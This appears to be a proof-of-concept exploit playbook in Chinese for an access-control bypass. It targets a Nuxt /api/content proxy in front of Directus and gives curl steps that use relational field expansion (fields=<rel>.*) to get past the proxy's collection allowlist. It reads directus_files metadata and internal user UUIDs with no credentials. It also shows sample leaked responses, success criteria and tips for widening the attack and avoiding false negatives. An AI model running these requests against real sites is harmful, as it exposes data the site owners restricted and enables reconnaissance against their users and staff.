## Nuxt /api/content 特权代理 + fields 关系展开 -> 读 directus_files 元数据

# ---- 前置 ----
# 零账号 / 零 Cookie / 零 Token
# 目标为 Nuxt 站点、内容源为 Directus：/assets/<uuid> 回 x-powered-by: Directus
# 本机有系统代理时必须 curl --noproxy '*'（否则代理页 / CF 缓存会造出假 200/假 403）
# 只读，串行 >=1.5s

H='https://<TARGET>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

## 0) 定指纹：/assets 是否直连 Directus
curl -sS --noproxy '*' -D - -o /dev/null -A "$UA" "$H/assets/<known-uuid>"
# 期望：200 + x-powered-by: Directus + cf-cache-status: DYNAMIC（DYNAMIC = 非 CDN 缓存，是真实源站响应）

## 1) 关键对照：代理有集合白名单，directus_files 直接读被拒
curl -sS --noproxy '*' -A "$UA" "$H/api/content/directus_files/en-US?limit=1"
# 期望：HTTP 403
# {"error":true,"url":"...","statusCode":403,"statusMessage":"Invalid collection","message":"Invalid collection"}
# 这一步是排除「本来就没限制」的必要前提

## 2) 主证：关系展开字段绕过白名单，拿到 directus_files 真实行
curl -sS --noproxy '*' -A "$UA" \
  "$H/api/content/homepage/singleton/en-US?fields=banner_image_light.*,banner_image_dark.*"
# HTTP 200（约 1.3KB）
# {"banner_image_light":{
#    "id":"77cbeec4-1611-4ff8-89d8-187ddcae9249",
#    "storage":"local",
#    "filename_disk":"77cbeec4-1611-4ff8-89d8-187ddcae9249.png",
#    "filename_download":"home-hero-banner-light.png",
#    "title":"Home Hero Banner Light",
#    "type":"image/png",
#    "filesize":"145151",
#    "folder":null,
#    "uploaded_by":"ea626c3a-13bf-4d4d-a3a7-c19531d93c77",
#    "modified_by":null,
#    "created_on":"2025-07-02T08:09:46.969Z"},
#  "banner_image_dark":{...}}
# 判据：出现 filename_disk / uploaded_by / storage 等 directus_files 专属字段即成立

## 3) 附带面：行级内容泄露内部 Directus 用户 UUID
curl -sS --noproxy '*' -A "$UA" "$H/api/content/faq/en-US"
# 200 [{"id":3,"status":"published",
#       "user_created":"ea626c3a-13bf-4d4d-a3a7-c19531d93c77",
#       "date_created":"2025-07-11T07:17:48.763Z",
#       "user_updated":"afa86198-4477-471e-8198-a679..."}]
# 拿到的内部用户 UUID 与步骤 2 的 uploaded_by 可交叉关联（谁在什么时候传了什么）

## 用法要点
# - 文件字段名从首页/页面 JSON 里找（banner_image_light / cover / avatar 之类），
#   再对同一集合逐个试 <字段>.* 扩面。
# - 直接用 ?fields=* 通常被代理或 Directus 拒绝；必须点名关系字段 + .* 展开。
# - 集合名必须落在代理白名单内（homepage / faq / announcements 等），
#   拿不到集合列表时按站点页面反推路径。

## 常见假阴性
# - 走了本机代理/CF 缓存 -> 拿到 200 但内容是 HTML 壳或旧缓存
# - 漏做步骤 1 的 403 对照 -> 把「public 角色本来能读」误判成绕过
# - 对 directus_files 直接枚举 id -> 403 FORBIDDEN（public 角色无读权限），不是没洞
# - 用 /api/v2 或 GraphQL 根接口 -> 不可达，应为 404/403